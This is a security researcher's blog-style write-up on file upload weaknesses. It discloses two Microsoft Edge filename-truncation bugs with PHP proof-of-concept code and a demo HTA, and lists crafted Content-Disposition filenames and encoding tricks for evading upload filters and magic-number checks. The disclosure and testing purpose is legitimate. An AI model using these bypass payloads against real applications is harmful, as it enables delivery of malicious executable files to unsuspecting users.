Recently I have been involved in testing different upload features in applications. Here are somethings I have learned.

Firefox is your friend. Before I go into detail on this, I think that Firefox implemented the response headers correctly. I disagree with a browser that makes assumptions about the characters in a filename. If a developer can not encode a filename correctly for the Content-Disposition header, that is on the developer. For example, if a developer 100% intended, for whatever reason, that a " or a [SPACE] be used in the header, the browser should not change that functionality.

_**Check out the links and try them in different browsers.**_

## Microsoft EDGE File Extension Truncation
Valid in version Microsoft Edge 42.17134.1.0

This was not the behavior in Microsoft Edge 40.15063.674.0

UPDATE - Exploit 1 is patched by Microsoft, fixed in Microsoft Edge 44.17763.1.0

UPDATE - Exploit 2 is a different bypass, vulnerable through 44.18362.1.0 (most recent version tested)

Normally with a filename is wrapped in "filename.ext", you expect the filename to be filename.ext

### Exploit 1
Microsoft Edge less than version 44.17763.1.0, you can insert a ; in your file name such as "filename.hta;.jpg"

You would expect the filename to be filename.hta;.jpg (at least that is how is works in other browsers), but not in Microsoft Edge. Microsoft Edge truncates the filename. Even though our content disposition is:

```
Content-Disposition: attachment; filename="evil.hta;.jpg"
```

#### Give it a try:
Open your favorite browser and see what happens when you access this url (as long as you didn't use edge, it should be a txt file. If you used Microsoft Edge, hopefully you got an html file prior to version 44.17763.1.0):

https://www.aswsec.com/pub-release/filetype/poc.php

Video of the issue in Microsoft Edge 42.17134.1.0 

https://github.com/awillard1/Pen-Test-Tools/blob/master/TestFiles/msedge.mp4

Proof of concept code
```
<?php
$fp = @fopen('test.txt','r');
header('Content-Type: "text/plain"');
header('Content-Disposition: attachment; filename="test.html;.txt"');
header("Content-Length:".filesize($fp));
fpassthru($fp);
fclose($fp)
?>

```

The file that it reads: https://www.aswsec.com/pub-release/filetype/test.txt

If the developer would have encoded the filename, this wouldn't have been an issue. The file would download properly as a txt. So, is this issue with the browser or is it with the developer.

```php
header('Content-Disposition: attachment; filename="test.html%3b.txt"');
```

### Exploit 2
Microsoft has determined that a fix for this issue will be considered in a future version of this product or service.

Who is impacted? Users browsing with Microsoft Edge <= 44.18362.1.0 visiting web applications that do not properly encode the filename. These users are vulnerable to downloading malicious files that have special characters in the filename which becomes truncated. Using '; in a filename bypasses the true extension of the file even when the filename is wrapped with quotes.

Video of the issue in Microsoft Edge 44.18362.1.0

https://github.com/awillard1/Pen-Test-Tools/blob/master/TestFiles/msedge2.mp4

#### Give it a try:
Open Microsoft Edge and visit:

https://www.aswsec.com/pub-release/filetype/hta.php

This will be set on the response:
```
Content-Disposition: attachment; filename="test.hta';.txt"
```

Notice that the quotes wrap the filename and it still downloaded the hta file. The content type is text/plain; however, the file that is downloaded is a hta extension and can be run after downloading.

The Sample Code of the file demoing the Proof of Concept at https://www.aswsec.com/pub-release/filetype/hta.php:
```
<?php
$fp = @fopen('test.hta.txt','r');
$str = "test.hta';.txt";

header('Content-Type: text/plain');
header('Content-Disposition: attachment; filename="'.$str.'"');
header("Content-Length:".filesize($fp));
fpassthru($fp);
fclose($fp)
?>
```

This results in the following response:

```
HTTP/1.1 200 OK
Content-Type: text/plain;charset=UTF-8
Connection: close
Date: Wed, 07 Aug 2019 17:04:58 GMT
Server: Apache
X-Powered-By: PHP/7.3.7
Content-Disposition: attachment; filename="test.hta';.txt"
Content-Length: 378

<HTA:APPLICATION
APPLICATIONNAME="aswsec"
BORDER="dialog"
ID="LDSupport"
SCROLL="no"
SINGLEINSTANCE="yes"
CAPTION="yes"
SYSMENU="yes"
SHOWINTASKBAR="yes"
contextMenu="no"
SELECTION="no"
icon="">
<script language="VBScript">
Set objShell = CreateObject("WScript.Shell")
strUser = objShell.ExpandEnvironmentStrings("%UserName%")
MsgBox(strUser)
</script>
```

This would normally have the filename test.hta';.txt and be a txt. However, notice the filename of your downloaded file. The .txt is stripped from the filename allowing the malicious file type.

## Not all periods are exactly the same

While a . and %2e are . that doesn't make them the same programmatically. 

If code is looking for
```csharp
indexOf('.')
```
That will not find %2e if that is what is sent to that line of code. While intercepting your upload, modify the content-disposition filename to see how the application handles the data:
```
-----------------------------13131533331276
Content-Disposition: form-data; name=uploadFile; filename="evil.pdf%2ehta"
```
The logic you hope will fail is:
1. they are looking for indexOf() or the lastIndexOf()
2. they look for 3 or 4 characters after that to determine the type but still allow the rest of the string to go along for the ride into the database.

When you call the file out, you are hoping that they have UrlDecoded %2e on the call of the file or if you are lucky, they stored %2e as . in the database.

In your response, you hope for:
```
Content-Disposition: attachment; filename="evil.pdf.hta"
```

## Wait when uploading to systems that use JavaScript checks

So when the file is chosen, certain applications run checks against that file prior to uploading. Use this to your advantage. Choose a fake valid type, wait for the checks to run, then when you upload, intercept the request and then make modifications to your filename, content type and body of the file (as needed).

## Content-Disposition Header

So for that reason, I love Firefox to test file upload character encoding issues. Here are a few I have run across:

1. filename is not wrapped in quotes
2. filename is wrapped in quotes
3. filename is wrapped in apostrophe

If not in quotes, spaces in a filename could be your friend to load a malicious filetype
If wrapped in quotes, put a " in the filename when uploading and see if you can get the response header to have "filename.EVILEXT".pdf 
if wrapped in apostrophe, pat a ' in the filename when uploading and see if you can get the response header to have 'filename.EVILEXT'.pdf

The above assumes that the Content-Disposition header is attachment or inline.

## File physically uploaded to server

What if you can get it to display on the server? Try uploading your file, when you intercept the request, use characters such as #,%23,?,%3F,;,%3B

I have tested several applications that fail to check for characters such as the above. 

The # or %23 indicate a bookmark/anchor in a page
The ? or %3F would allow you to indicate that you have a querystring
The ; or %3B would allow you to potentially separate your URL, as seen with certain applications that have JSESSIONID show up in the URL.

There are many other things to attempt to break. Sometimes using the encoded values in the filename will get converted to the appropriate character on the response.

Don't stop trying to break this just because the basic things failed. Sometimes null bytes work or %0D,%0A etc may allow you to bypass something.

The mime type may need to be modified if they are trying to test that.
Sometimes they actually test the file type but they don't check for EOF. This is great for us because you can have all the junk you want in a file for jsp, asp, hta, htm, and other types. Recommend opening a web browser, create a tab and navigate to about:blank, then print that file to PDF. Open your favorite text editor, go to the last line in the file and insert your malicious payload. If you are able to create a file that bypasses the filename restrictions, and magic number check, you could potentially get you evil payload to impact other users.

Samples of Content-Disposition

```
-----------------------------13131533331276
Content-Disposition: form-data; name=uploadFile; filename='evil.hta".pdf'
Content-Type: text/html
```

```
-----------------------------13131533331276
Content-Disposition: form-data; name=uploadFile; filename="evil.hta".pdf"
Content-Type: text/html
```

```
-----------------------------13131533331276
Content-Disposition: form-data; name=uploadFile; filename=evil.hta".pdf
Content-Type: text/html
```

```
-----------------------------13131533331276
Content-Disposition: form-data; name=uploadFile; filename="evil.hta .pdf"
Content-Type: text/html
```

```
-----------------------------13131533331276
Content-Disposition: form-data; name=uploadFile; filename="evil.hta%27.pdf"
Content-Type: text/html
```

```
-----------------------------13131533331276
Content-Disposition: form-data; name=uploadFile; filename=evil.hta%27.pdf
Content-Type: text/html
```

## What to look for on the response (in your debugging proxy)
You need to be looking out for the Content-Disposition Response Header
Here are a few that would indicate a Firefox user would be able to possibly run your file.

```
Content-Disposition: attachment; filename="evil.hta".pdf"
Content-Disposition: attachment; filename=evil.hta .pdf
Content-Disposition: attachment; filename='evil.hta'.pdf'
```
The file I use for my hta file is a simple MsgBox of the user environment variable. [Not Evil HTA file](https://github.com/awillard1/Pen-Test-Tools/blob/master/TestFiles/demo.hta)

## Try It

See use the URLs below so see what happens in different browsers. I have removed the Content-Type header, as this is an issue in a lot of software.

The code for the pages below is at:

https://github.com/awillard1/Pen-Test-Tools/tree/master/escapes/php-poc
### Content-Disposition where file name is not wrapped with " or '
https://www.aswsec.com/pub-release/filetype/poc-none.php?s=%20

https://www.aswsec.com/pub-release/filetype/poc-none.php?s=;

https://www.aswsec.com/pub-release/filetype/poc-none.php?s=%22
### Content-Disposition wrapped in '
https://www.aswsec.com/pub-release/filetype/poc-apos.php?s=%27

https://www.aswsec.com/pub-release/filetype/poc-apos.php?s=%22
### Content-Disposition wrapped in "
https://www.aswsec.com/pub-release/filetype/poc-quote.php?s=%22

https://www.aswsec.com/pub-release/filetype/poc-quote.php?s=%27
